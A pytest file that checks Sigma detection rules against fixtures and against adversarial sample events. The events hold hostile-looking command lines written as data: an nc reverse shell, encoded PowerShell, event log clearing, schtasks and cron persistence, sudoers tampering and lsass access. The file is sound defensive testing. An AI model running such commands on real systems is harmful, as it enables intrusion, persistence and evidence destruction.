from __future__ import annotations

from pathlib import Path

import pytest
import yaml

from dac_pipeline.evaluator import evaluate_event, evaluate_rule_against_fixtures

REPO_ROOT = Path(__file__).resolve().parents[1]
RULES_DIR = REPO_ROOT / "detections" / "sigma"
FIXTURES_DIR = REPO_ROOT / "detections" / "tests" / "fixtures"
ALL_RULE_PATHS = sorted(RULES_DIR.rglob("*.yml"))


@pytest.mark.parametrize("rule_path", ALL_RULE_PATHS, ids=lambda p: p.stem)
def test_rule_regression_fixtures(rule_path: Path) -> None:
    result = evaluate_rule_against_fixtures(rule_path, FIXTURES_DIR)
    assert result.positive_total >= 2
    assert result.negative_total >= 2
    assert result.true_positives == result.positive_total, f"Missed TP: {result.failures}"
    assert result.false_negatives == 0, f"False negatives: {result.failures}"
    assert result.false_positives == 0, f"False positives: {result.failures}"
    assert result.passed is True


def _load_rule(relative: str) -> dict:
    return yaml.safe_load((RULES_DIR / relative).read_text(encoding="utf-8"))


def test_adversarial_powershell_flags() -> None:
    rule = _load_rule("windows/win_sysmon_encoded_powershell.yml")
    evasion_event = {
        "Image": "C:\\Program Files\\PowerShell\\7\\pwsh.exe",
        "OriginalFileName": "pwsh.dll",
        "CommandLine": "pwsh.exe -NoP -eNc UwB0AGEAcgB0AC0AUwBsAGUAZQBwACAANQA=",
    }
    near_miss_event = {
        "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        "OriginalFileName": "PowerShell.EXE",
        "CommandLine": "powershell.exe -ErrorAction Stop -ExecutionPolicy Bypass -File C:\\Ops\\check.ps1",
    }
    assert evaluate_event(rule, evasion_event) is True
    assert evaluate_event(rule, near_miss_event) is False


def test_adversarial_lsass_spoofed_path_not_excluded() -> None:
    rule = _load_rule("windows/win_sysmon_lsass_memory_access.yml")
    spoofed = {
        "SourceImage": "C:\\Temp\\csrss.exe",
        "TargetImage": "C:\\Windows\\System32\\lsass.exe",
        "GrantedAccess": "0x1010",
    }
    legit = {
        "SourceImage": "C:\\Windows\\System32\\csrss.exe",
        "TargetImage": "C:\\Windows\\System32\\lsass.exe",
        "GrantedAccess": "0x1010",
    }
    assert evaluate_event(rule, spoofed) is True
    assert evaluate_event(rule, legit) is False


def test_adversarial_schtasks_maintenance_bypass_blocked() -> None:
    rule = _load_rule("windows/win_sysmon_schtasks_persistence.yml")
    bypass = {
        "Image": "C:\\Windows\\System32\\schtasks.exe",
        "OriginalFileName": "schtasks.exe",
        "CommandLine": (
            'schtasks /create /tn "FakeMaint" /tr '
            '"powershell.exe -File C:\\Users\\Public\\p.ps1 C:\\Windows\\System32\\cleanmgr.exe" /sc daily'
        ),
    }
    assert evaluate_event(rule, bypass) is True


def test_adversarial_crontab_list_is_not_persistence() -> None:
    rule = _load_rule("linux/lnx_auditd_cron_persistence.yml")
    assert evaluate_event(rule, {"exe": "/usr/bin/crontab", "proctitle": "crontab -l", "name": ""}) is False
    assert (
        evaluate_event(
            rule,
            {"exe": "/usr/bin/crontab", "proctitle": "crontab /tmp/persist.cron", "name": ""},
        )
        is True
    )


def test_adversarial_xdp_ecs_nested_and_flat_lookup() -> None:
    rule = _load_rule("network/net_xdp_l2_guard_ddos_autoban.yml")
    flat_event = {
        "event.action": "xdp_drop",
        "xdp.event_type": "AUTO_BAN",
        "xdp.pps_estimate": 1500,
    }
    below_threshold = {
        "event": {"action": "xdp_drop"},
        "xdp": {"event_type": "AUTO_BAN", "pps_estimate": 999},
    }
    assert evaluate_event(rule, flat_event) is True
    assert evaluate_event(rule, below_threshold) is False


def test_stage4_adversarial_bypasses_and_evaluator_fixes() -> None:
    import math
    import time

    from dac_pipeline.evaluator import _base64offset_variants, _match_single_value

    # 1. schtasks maintenance filter must not be hijacked by shell chaining
    schtasks = _load_rule("windows/win_sysmon_schtasks_persistence.yml")
    chained = {
        "Image": "C:\\Windows\\System32\\schtasks.exe",
        "OriginalFileName": "schtasks.exe",
        "CommandLine": (
            'schtasks /create /tn "X" /tr '
            '"C:\\Windows\\System32\\cleanmgr.exe & powershell.exe -File C:\\Users\\Public\\p.ps1" /sc daily'
        ),
    }
    assert evaluate_event(schtasks, chained) is True

    # 2. sudoers visudo exclusion must not suppress EDITOR= hijack or NOPASSWD: /bin/bash
    sudoers = _load_rule("linux/lnx_auditd_sudoers_tampering.yml")
    assert (
        evaluate_event(
            sudoers,
            {
                "exe": "/usr/sbin/visudo",
                "proctitle": "EDITOR=/tmp/inject.sh /usr/sbin/visudo",
                "name": "/etc/sudoers",
            },
        )
        is True
    )
    assert (
        evaluate_event(
            sudoers,
            {
                "exe": "/usr/bin/bash",
                "proctitle": "echo 'web ALL=(root) NOPASSWD: /bin/bash'",
                "name": "",
            },
        )
        is True
    )

    # 3. SMB admin share filter_backup_accounts must not be bypassed by suffix spoofing
    smb = _load_rule("windows/win_security_admin_share_lateral.yml")
    assert (
        evaluate_event(
            smb,
            {
                "EventID": 5145,
                "SubjectUserName": "attacker_svc_backup",
                "ShareName": "\\\\DC01\\ADMIN$",
                "RelativeTargetName": "PSEXESVC.exe",
                "IpAddress": "10.0.20.44",
            },
        )
        is True
    )
    assert (
        evaluate_event(
            smb,
            {
                "EventID": 5140,
                "SubjectUserName": "j.kowalski",
                "ShareName": "\\\\DC01\\C$\\",
                "IpAddress": "10.0.20.44",
            },
        )
        is True
    )

    # 4. Event log clearing must catch .NET EventLogSession).ClearLog and quoted "cl"
    evlog = _load_rule("windows/win_sysmon_eventlog_clearing.yml")
    assert (
        evaluate_event(
            evlog,
            {
                "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "CommandLine": (
                    'powershell.exe -c "(New-Object System.Diagnostics.Eventing.Reader.'
                    "EventLogSession).ClearLog('Security')\""
                ),
            },
        )
        is True
    )
    assert (
        evaluate_event(
            evlog,
            {
                "Image": "C:\\Windows\\System32\\wevtutil.exe",
                "CommandLine": 'wevtutil.exe "cl" Security',
            },
        )
        is True
    )

    # 5. Reverse shell must catch full paths, avoid mkfifo+ssh FP, and stay linear-time
    revshell = _load_rule("linux/lnx_auditd_reverse_shell.yml")
    assert evaluate_event(revshell, {"proctitle": "/usr/bin/nc -e /bin/sh 198.51.100.1 4444"}) is True
    assert evaluate_event(revshell, {"proctitle": "mkfifo /tmp/pipe && ssh user@host cat /tmp/pipe"}) is False
    t0 = time.perf_counter()
    evaluate_event(revshell, {"proctitle": "socat " * 800 + "x"})
    assert (time.perf_counter() - t0) < 0.25

    # 6. Cron persistence must catch /usr/bin/crontab and /etc/cron.daily/
    cron = _load_rule("linux/lnx_auditd_cron_persistence.yml")
    assert evaluate_event(cron, {"exe": "/usr/bin/crontab", "proctitle": "/usr/bin/crontab -e"}) is True
    assert evaluate_event(cron, {"exe": "/usr/bin/cp", "name": "/etc/cron.daily/job"}) is True
    assert (
        evaluate_event(
            cron,
            {
                "exe": "/usr/bin/dpkg",
                "proctitle": "dpkg -i /tmp/backdoor.deb",
                "name": "/etc/cron.d/backdoor",
            },
        )
        is True
    )

    # 7. Encoded PowerShell must catch short Base64, colon syntax, en-dash, and powershell_ise.exe
    ps = _load_rule("windows/win_sysmon_encoded_powershell.yml")
    assert (
        evaluate_event(
            ps,
            {
                "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell_ise.exe",
                "CommandLine": "powershell_ise.exe -EncodedCommand:aQBkAA==",
            },
        )
        is True
    )
    assert (
        evaluate_event(
            ps,
            {
                "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "CommandLine": "powershell.exe \u2013enc aQBkAA==;",
            },
        )
        is True
    )

    # 8. Evaluator correctness: base64offset (all 3 alignments), bool/inf rejection, literal brackets
    import base64

    variants = _base64offset_variants("cmd")
    for prefix in (b"", b"X", b"XY"):
        encoded = base64.b64encode(prefix + b"cmd" + b"Z").decode("ascii")
        assert any(v in encoded for v in variants), f"{variants} not found in {encoded}"
    assert _match_single_value(True, 1, {"gte"}) is False
    assert _match_single_value("inf", 1000, {"gte"}) is False
    assert _match_single_value("foo[0]bar", "foo[0]*", set()) is True
    assert math.isfinite(1.0)

